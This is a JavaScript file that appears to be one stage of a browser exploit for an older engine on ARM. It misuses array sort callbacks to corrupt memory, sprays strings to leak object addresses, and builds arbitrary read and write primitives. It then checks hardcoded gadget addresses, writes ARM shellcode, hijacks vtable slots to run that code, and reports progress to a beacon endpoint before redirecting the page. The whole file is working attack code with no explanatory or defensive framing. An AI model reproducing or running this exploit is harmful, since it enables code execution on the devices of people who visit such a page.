
var out=document.getElementById("out");
function beacon(s){try{var x=new XMLHttpRequest();x.open("GET","/b?e="+encodeURIComponent(s)+"&t="+(new Date().getTime()),false);x.send(null);return;}catch(e){} try{(new Image()).src="/b?e="+encodeURIComponent(s)+"&t="+(new Date().getTime());}catch(e){}}
function log(s){try{out.innerHTML+=s+"\n";}catch(e){} beacon(s);}
function h4(n){var s=(n>>>0).toString(16);while(s.length<4)s="0"+s;return s;}
function hx8(n){var s=(n>>>0).toString(16);while(s.length<8)s="0"+s;return s;}
var PI=Math.PI;
function mk64(){var a=[];for(var j=0;j<64;j++)a[j]=PI;return a;}
var MIN=Number.MIN_VALUE;
log("S16_LOADED");
try {
  var strings=new Array(60); for(var si=0;si<60;si++) strings[si]="";
  var safety=new Array(100); for(var sj=0;sj<100;sj++) safety[sj]=null;
  var A=[]; for(var i=0;i<64;i++) A[i]=1000+i;
  var C=[]; C[0]=1; C[9999]=12345;
  var D=[];
  var M=[]; M[0]=D; for(var mi=1;mi<64;mi++) M[mi]=C;
  var LK=8;
  var leakLens=[]; var leakTmpls=[];
  for(var ll=100;ll<=520;ll+=2){
    var lt=new Array(ll); for(var lj=0;lj<ll;lj++) lt[lj]="\u0000";
    leakLens.push(ll); leakTmpls.push(lt);
  }
  var spr=new Array(leakLens.length*LK);
  var mfirst=true;
  M.sort(function(x,y){
    if(mfirst){
      mfirst=false; M[512]=2000000;
      var pp=0; for(var lt2=0;lt2<leakTmpls.length;lt2++){ for(var kk=0;kk<LK;kk++) spr[pp++]=leakTmpls[lt2].join(""); }
    }
    if(x===D && y!==D) return -1;
    if(y===D && x!==D) return 1;
    return 0;
  });
  var found=-1;
  for(var si2=0;si2<spr.length && found<0;si2++){ var st=spr[si2]; if(st && st.charCodeAt(12)!==0) found=si2; }
  log("S16_LEAK_FOUND "+found);
  if(found>=0){
    var s0=spr[found];
    var D_addr=(s0.charCodeAt(12)|(s0.charCodeAt(13)<<16))>>>0;
    var C_addr=(s0.charCodeAt(16)|(s0.charCodeAt(17)<<16))>>>0;
    log("S16_ADDR0 D=0x"+D_addr.toString(16)+" C=0x"+C_addr.toString(16));
    var V0=100*MIN; A[0]=V0; A[1]=0;
    var A_S=0; var first=true;
    A.sort(function(x,y){
      if(first){ first=false; A.splice(0,3); }
      var rx=3, ry=3;
      if(x===V0) rx=0; else if(x===0) rx=1; else if(typeof x==="number" && x>1e-320 && x<1e-300){ rx=2; if(A_S===0) A_S=Math.round(x/MIN); }
      if(y===V0) ry=0; else if(y===0) ry=1; else if(typeof y==="number" && y>1e-320 && y<1e-300){ ry=2; if(A_S===0) A_S=Math.round(y/MIN); }
      if(rx!==ry) return rx-ry;
      if(typeof x==="number" && typeof y==="number") return x-y;
      return 0;
    });
    log("S16_S1 AS=0x"+A_S.toString(16)+" Alen="+A.length+" A0="+String(A[0]));
    if(A_S!==0){
      var bits=new Array(140); for(var bi=0;bi<140;bi++) bits[bi]=0;
      function set32(off,val){ val=val>>>0; bits[off>>1]=val&0xffff; bits[(off>>1)+1]=(val>>>16)&0xffff; }
      set32(0,(C_addr+0x2c)>>>0); set32(4,1); set32(8,0); set32(0xc,1); set32(0x10,0);
      var chars=new Array(140); for(var ci=0;ci<140;ci++) chars[ci]=String.fromCharCode(bits[ci]);
      var zc="\u0000"; var mapLens=[]; var mapTmpls=[];
      for(var ml=150;ml<=360;ml+=1){ var mt=new Array(ml); for(var mj=0;mj<ml;mj++) mt[mj]=(mj<140?chars[mj]:zc); mapLens.push(ml); mapTmpls.push(mt); }
      var mapK=4; var mapSpray=new Array(mapLens.length*mapK);
      A[300]=12345;
      var mp=0; for(var mt2=0;mt2<mapTmpls.length;mt2++){ for(var mk=0;mk<mapK;mk++) mapSpray[mp++]=mapTmpls[mt2].join(""); }
      log("S16_SPRAYED n="+mapSpray.length);
      var mapPtrDouble=A_S*MIN;
      var B=[]; for(var bi2=0;bi2<64;bi2++) B[bi2]=2000+bi2;
      B.length=20000; B[0]=mapPtrDouble;
      var firstB=true;
      B.sort(function(x,y){
        if(firstB){ firstB=false; B.splice(0,2); }
        if(x===mapPtrDouble) return -1;
        if(y===mapPtrDouble) return 1;
        if(typeof x==="number" && typeof y==="number") return x-y;
        return 0;
      });
      log("S16_BSORT Blen="+B.length+" B0="+String(B[0]));
      function bitsToDouble(lo,hi){
        lo=lo>>>0; hi=hi>>>0;
        var neg=(hi&0x80000000)?true:false; var exp=(hi>>>20)&0x7ff; var mantHi=hi&0xfffff;
        if(exp===0){ var mv=(mantHi*4294967296+lo)*MIN; return neg?-mv:mv; }
        var m2=mantHi*4294967296+lo; var frac=1+m2/4503599627370496; var vv=frac*Math.pow(2,exp-1023); return neg?-vv:vv;
      }
      function bitsOf(x){
        if(x===0){ return (1/x===-Infinity)?[0,0x80000000]:[0,0]; }
        var sign=(x<0)?0x80000000:0; var a=(x<0)?-x:x;
        if(a<2.2250738585072014e-308){ var m=Math.round(a/MIN); var lo=m%4294967296; var hi=sign+Math.floor(m/4294967296); return [lo>>>0,hi>>>0]; }
        var e=Math.floor(Math.log(a)/Math.LN2); var pw=Math.pow(2,e);
        while(a>=pw*2){ e++; pw*=2; } while(a<pw){ e--; pw/=2; }
        var frac=a/pw-1; var m2=Math.round(frac*4503599627370496);
        if(m2>=4503599627370496){ m2-=4503599627370496; e++; }
        var hiM=Math.floor(m2/4294967296); var lo2=m2%4294967296; var exp=e+1023; var hi2=sign+((exp&0x7ff)*1048576)+(hiM&1048575); return [lo2>>>0,hi2>>>0];
      }
      function readRaw(T,maxi){
        for(var ii=0;ii<maxi;ii++){ var PP=(T-0x18-8*ii)>>>0; B[15000]=PP*MIN; var RV=C[ii]; if(RV!==undefined){ var bb=bitsOf(RV); return [ii,bb[0],bb[1]]; } }
        return null;
      }
      function findIdx(T,maxi){
        for(var ii=0;ii<maxi;ii++){ var PP=(T-0x18-8*ii)>>>0; B[15000]=PP*MIN; var RV=C[ii]; if(RV!==undefined) return ii; }
        return -1;
      }
      function writeQ(T,lo,hi){
        var idx=findIdx(T,400);
        if(idx<0) return -1;
        var PP=(T-0x18-8*idx)>>>0;
        B[15000]=PP*MIN;
        C[idx]=bitsToDouble(lo,hi);
        return idx;
      }
      function encMovW(rd,imm,top){
        var base=top?0xE3400000:0xE3000000;
        return (base + (((imm>>>12)&0xf)*65536) + ((rd&0xf)*4096) + (imm&0xfff))>>>0;
      }
      var rC=readRaw(C_addr,400);
      var rD=readRaw(D_addr,400);
      log("S16_COBJ vt=0x"+(rC?hx8(rC[1]):"nil")+" st=0x"+(rC?hx8(rC[2]):"nil"));
      log("S16_DOBJ vt=0x"+(rD?hx8(rD[1]):"nil")+" st=0x"+(rD?hx8(rD[2]):"nil"));
      if(rC && rD && rC[1]===0xd4b724 && rD[1]===0xd4b724){
        var vlC=readRaw((C_addr+0x2c)>>>0,400);
        var vlD=readRaw((D_addr+0x2c)>>>0,400);
        log("S16_VL C="+(vlC?vlC[1]:-1)+" D="+(vlD?vlD[1]:-1));
        if(vlC && vlD && vlC[1]===0 && vlD[1]!==0){
          var tmpAddr=D_addr; D_addr=C_addr; C_addr=tmpAddr;
          var tmpR=rD; rD=rC; rC=tmpR;
          log("S16_SWAPPED");
        }
        var structC=rC[2]>>>0; var structD=rD[2]>>>0;
        var rg=readRaw(0x39de94,400);
        var rp=readRaw(0x6542fc,400);
        log("S16_RG "+(rg?hx8(rg[1])+","+hx8(rg[2]):"nil")+" RP="+(rp?hx8(rp[1])+","+hx8(rp[2]):"nil"));
        if(rg && rp && rg[1]===0x6800b510 && rg[2]===0x688a6901 && rp[1]===0x41f0e92d && rp[2]===0x181cf24f){
          var V =((A_S+0x20)>>>0);
          var P =((A_S+0x40)>>>0);
          var SHELL=((A_S+0x80)>>>0);
          var V2 =((C_addr-0x50)>>>0);
          log("S16_LAY V=0x"+V.toString(16)+" P=0x"+P.toString(16)+" SHELL=0x"+SHELL.toString(16)+" V2=0x"+V2.toString(16));
          var sz=(0x1000-(V&0xfff))>>>0; if(sz<0x10) sz=0x10;
          log("S16_SZ "+sz.toString(16));
          var w0=writeQ((A_S+0x30)>>>0,P,sz);
          var w1=writeQ((A_S+0x48)>>>0,0x6542fd,0);
          var lo=C_addr&0xffff; var hi=(C_addr>>>16)&0xffff;
          var sw=[];
          sw[0]=encMovW(0,lo,false); sw[1]=encMovW(0,hi,true);
          sw[2]=encMovW(1,0xb724,false); sw[3]=encMovW(1,0x00d4,true);
          sw[4]=0xE5801000;
          sw[5]=encMovW(2,0x5678,false); sw[6]=encMovW(2,0x1234,true);
          sw[7]=0xE5802038;
          sw[8]=0xE3E02000;
          sw[9]=0xE580203C;
          sw[10]=0xE3A00000;
          sw[11]=0xE12FFF1E;
          var ws=[];
          for(var qi=0;qi<6;qi++){ ws[qi]=writeQ((A_S+0x80+qi*8)>>>0,sw[qi*2],sw[qi*2+1]); }
          // first trigger check: harmless named-property get via vtable slot +0x58
          var wS=writeQ((A_S+0x78)>>>0,0x687d19,0);
          var wD=writeQ(D_addr,V,structD);
          log("S16_DISP_READY "+wS+","+wD);
          var dtest=D.aaa;
          log("S16_DISP_OK "+String(dtest));
          // now arm slot +0x58 with the callback gadget
          var wG=writeQ((A_S+0x78)>>>0,0x39de95,0);
          var wL=writeQ((C_addr+0x20)>>>0,0x10,0);
          var wF=writeQ((C_addr+0x08)>>>0,SHELL,0);
          var wV=writeQ(C_addr,V2,structC);
          log("S16_WR "+w0+","+w1+","+wG+" shell="+ws.join(".")+" D="+wD+" L="+wL+" F="+wF+" V="+wV);
          B[15000]=(((C_addr+0x20)>>>0)*MIN);
          log("S16_READY");
          var dzz=D.zzz;
          var czz=C.zzz;
          log("S16_M1M2_DONE d="+String(dzz)+" c="+String(czz));
          var got=C[0];
          log("S16_GOT "+String(got)+" type="+(typeof got));
          if(got===0x12345678) log("S16_SUCCESS"); else log("S16_FAIL_GOT");
        } else { log("S16_BADGADGET"); }
      } else { log("S16_BADOBJ"); }
    }
  }
} catch(e){ log("S16_EXC "+e); }
log("S16_DONE");
setTimeout(function(){try{location.replace("/t");}catch(e){}},300);
